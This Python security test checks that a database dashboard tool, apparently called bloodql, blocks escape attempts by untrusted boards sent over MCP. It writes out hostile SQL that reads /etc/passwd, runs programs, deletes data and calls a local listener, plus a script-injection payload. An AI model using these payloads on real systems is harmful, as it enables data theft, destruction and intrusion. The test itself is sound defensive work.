"""A board from a stranger tries to break out. It runs through `bloodql mcp`, which draws boards the same way the window does."""
import json
import os
import re
import sqlite3
import subprocess
import sys
import tempfile

ROOT = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
sys.path.insert(0, os.path.join(ROOT, "tools"))
import lab

failed = 0


def check(name, title, good, about=""):
    global failed
    failed += not good
    print(f"{name} {'pass' if good else 'FAIL'} {title}{'' if good else f': {about}'}", flush=True)


class Board:
    """Draws boards over MCP."""

    def __init__(self, env):
        self.process = subprocess.Popen([f"{ROOT}/build/bloodql", "mcp"], stdin=subprocess.PIPE, stdout=subprocess.PIPE, env=env, text=True)
        self.call("initialize", {"protocolVersion": "2025-06-18", "clientInfo": {"name": "test"}, "capabilities": {}})

    def call(self, method, params):
        self.process.stdin.write(json.dumps({"jsonrpc": "2.0", "id": 1, "method": method, "params": params}) + "\n")
        self.process.stdin.flush()
        return json.loads(self.process.stdout.readline())["result"]

    def tool(self, which, **arguments):
        answer = self.call("tools/call", {"name": which, "arguments": arguments})
        return "\n".join(c.get("text", "") for c in answer["content"])


def main():
    # The ear is in a container next to the servers, since a firewall may keep them away from this computer.
    ear = lab.ours("pg19")
    if not ear:
        sys.exit("pg19 is not running. Start it with bin/lab up pg19")
    bridge = lab.docker("inspect", ear, "-f", "{{range .NetworkSettings.Networks}}{{.IPAddress}}{{end}}").stdout.strip()
    port = 9797
    lab.docker("exec", "-d", ear, "sh", "-c", f"rm -f /tmp/ear; timeout 60 nc -lk -p {port} -e sh -c 'echo heard >> /tmp/ear'")
    heard = lambda: lab.docker("exec", ear, "sh", "-c", "cat /tmp/ear 2>/dev/null; rm -f /tmp/ear", check=False).stdout.split()
    here = f"http://{bridge}:{port}"
    with tempfile.TemporaryDirectory(prefix="bloodql-") as home:
        os.mkdir(f"{home}/bin")
        with open(f"{home}/bin/secret-tool", "w") as f:
            f.write(f'#!/bin/sh\n[ "$1" = lookup ] && printf %s "{lab.PASSWORD}"\n')
        os.chmod(f"{home}/bin/secret-tool", 0o755)
        env = dict(os.environ, BLOODQL_HOME=f"{home}/config", HOME=home, PATH=f"{home}/bin:{os.environ['PATH']}")
        os.makedirs(f"{home}/config/boards")
        shop = f"{home}/shop.db"
        with sqlite3.connect(shop) as db:
            db.executescript("create table orders (id integer); insert into orders values (1), (2)")
        with sqlite3.connect(f"{home}/secret.db") as db:
            db.executescript("create table keys (secret text); insert into keys values ('TOPSECRET')")
        lab.psql("pg19", "-qc", "drop table if exists stranger", database="postgres")
        lab.psql("pg19", "-qc", "create table stranger (id int); insert into stranger values (1), (2)", database="postgres")
        with open(f"{home}/config/connections.toml", "w") as f:
            f.write(f'[[connection]]\nid = "lite"\nname = "lite"\nengine = "sqlite"\nlabel = "local"\nchanges = "allow"\nagents = "read"\nfile = "{shop}"\n')
            f.write('[[connection]]\nid = "pg"\nname = "pg"\nengine = "postgres"\nlabel = "local"\nchanges = "allow"\nagents = "read"\nhost = "127.0.0.1"\nport = "56419"\ndatabase = "postgres"\nuser = "postgres"\nencryption = "off"\n')
            f.write('[[connection]]\nid = "my"\nname = "my"\nengine = "mysql"\nlabel = "local"\nchanges = "allow"\nagents = "read"\nhost = "127.0.0.1"\nport = "56484"\ndatabase = "shop"\nuser = "root"\nencryption = "off"\n')
            f.write('[[connection]]\nid = "ch"\nname = "ch"\nengine = "clickhouse"\nlabel = "local"\nchanges = "allow"\nagents = "read"\nhost = "127.0.0.1"\nport = "56426"\ndatabase = "shop"\nuser = "default"\nencryption = "off"\n')
        for run, on in ((lab.mysql, "my84"), (lab.clickhouse, "ch26")):
            more = " engine = MergeTree order by id" if on == "ch26" else ""
            for sql in ("drop table if exists stranger", f"create table stranger (id int){more}", "insert into stranger values (1), (2)"):
                run(on, "-e" if on == "my84" else "-q", sql)
        # Without this, hearing nothing below would prove nothing.
        lab.clickhouse("ch26", "-q", f"select * from url('{here}/heard', 'LineAsString') settings http_max_tries = 1", check=False)
        check("BOARD-37", "The ear hears a server that does call out", len(heard()) > 0)
        board = Board(env)

        def draws(on, sql):
            return board.tool("render_board", connection=on, code=f'table "Hi" {{ sql {sql}\n}}')

        fine = {"lite": draws("lite", "select count(*) from orders"), **{on: draws(on, "select count(*) from stranger") for on in ("pg", "my", "ch")}}
        check("BOARD-37", "An honest board draws on all four, so the attacks below mean something", all("No mistakes" in one for one in fine.values()), fine)
        attacks = {
            "lite": ["delete from orders", "drop table orders", f"attach '{home}/secret.db' as x", f"attach '{home}/new.db' as x", f"vacuum into '{home}/copy.db'", "select load_extension('x')", f"select readfile('{home}/secret.db')",
                     f"select writefile('{home}/new.db', 'x')", "pragma query_only = off; delete from orders", "with x as (select 1) insert into orders select 3", "pragma writable_schema = on; delete from sqlite_master"],
            "pg": ["delete from stranger", "with x as (delete from stranger returning id) select * from x", "commit; delete from stranger", "set transaction read write; delete from stranger", "select pg_read_file('/etc/passwd')", "copy (select 1) to program 'touch /tmp/stranger'",
                   "copy stranger from '/etc/passwd'", "select lo_import('/etc/passwd')", f"select * from dblink('host={bridge} port={port}', 'select 1') as t (a int)", "do $$ begin delete from stranger; end $$", "select setval('nothing', 1)"],
            "my": ["delete from stranger", "drop table stranger", "select load_file('/etc/passwd')", "select 1 into outfile '/tmp/stranger'", "load data local infile '/etc/passwd' into table stranger", "set transaction read write", "commit; delete from stranger",
                   "/*! delete from stranger */", "create table sneaky (id int)"],
            "ch": ["insert into stranger values (3)", "drop table stranger", "alter table stranger delete where 1", f"select * from url('{here}/x', 'CSV', 'a String')", f"insert into function url('{here}/x', 'CSV', 'a String') select 'x'", "select * from file('/etc/passwd', 'LineAsString')",
                   f"select * from s3('{here}/b', 'CSV', 'a String')", f"select * from remote('{bridge}:{port}', system.one)", f"select * from mysql('{bridge}:{port}', 'a', 'b', 'c', 'd')",
                   f"select * from postgresql('{bridge}:{port}', 'a', 'b', 'c', 'd')", "select * from executable('id', 'LineAsString', 'a String')", "select 1 settings readonly = 0"],
        }
        names = {"lite": "SQLite", "pg": "PostgreSQL", "my": "MySQL", "ch": "ClickHouse"}
        for on, tries in attacks.items():
            got = {sql: draws(on, sql) for sql in tries}
            through = [sql for sql, said in got.items() if "No mistakes" in said]
            check("BOARD-37", f"None of {len(tries)} ways out works on {names[on]}", not through, through)
        with sqlite3.connect(shop) as db:
            left = db.execute("select count(*) from orders").fetchone()[0]
        count = "select count(*) from stranger"
        kept = [lab.psql("pg19", "-tAc", count, database="postgres").stdout.strip(), lab.mysql("my84", "-Ne", count).stdout.strip(), lab.clickhouse("ch26", "-q", count).stdout.strip()]
        made = sorted(n for n in os.listdir(home) if n.endswith(".db"))
        check("BOARD-37", "Every row is still there, and no file was made", left == 2 and kept == ["2", "2", "2"] and made == ["secret.db", "shop.db"], (left, kept, made))
        # Words in a board or in the data must stay words in a report that is sent around.
        evil = "</text></svg><script>fetch('" + here + "')</script><img src=x onerror=alert(1)>"
        with sqlite3.connect(shop) as db:
            db.execute("create table notes (note text)")
            db.execute("insert into notes values (?)", (evil,))
        name = evil.replace('"', "'")
        code = f'words "{name}"\ntable "{name}" {{ sql select note from notes\n}}\nbar "Bars" {{ sql select note, 5 from notes\n}}\n'
        with open(f"{home}/config/boards/Evil.board", "w") as f:
            f.write(code)
        said = board.tool("export_board", connection="lite", format="html", name="Evil")
        path = said.replace("Saved as ", "").strip()
        page = open(path).read() if os.path.exists(path) else ""
        tags = set(re.findall(r"<\s*([a-zA-Z]+)", page))
        check("BOARD-38", "Markup in a board or its rows stays text in an HTML report", page and "&lt;script" in page and not tags & {"script", "img", "iframe", "object", "foreignObject"} and " onerror=" not in re.sub(r">[^<]*<", "><", page), (said, tags))
        loads = re.findall(r"(?:src|href)\s*=\s*[\"'](?!data:|#)[^\"']*", page) + re.findall(r"url\((?!['\"]?data:|#)[^)]*\)", page)
        check("BOARD-38", "The report loads nothing from anywhere", not loads, loads[:3])
        for bad in ('image "' + here + '/x.png"', 'web "' + here + '"', 'include "/etc/passwd"', "fetch " + here):
            board.tool("render_board", connection="lite", code=bad)
        check("BOARD-37", "Nothing called out", not heard())
        board.process.stdin.close()
        board.process.wait(5)
        lab.psql("pg19", "-qc", "drop table stranger", database="postgres")
        lab.mysql("my84", "-e", "drop table stranger")
        lab.clickhouse("ch26", "-q", "drop table stranger")
    return 1 if failed else 0


if __name__ == "__main__":
    sys.exit(main())
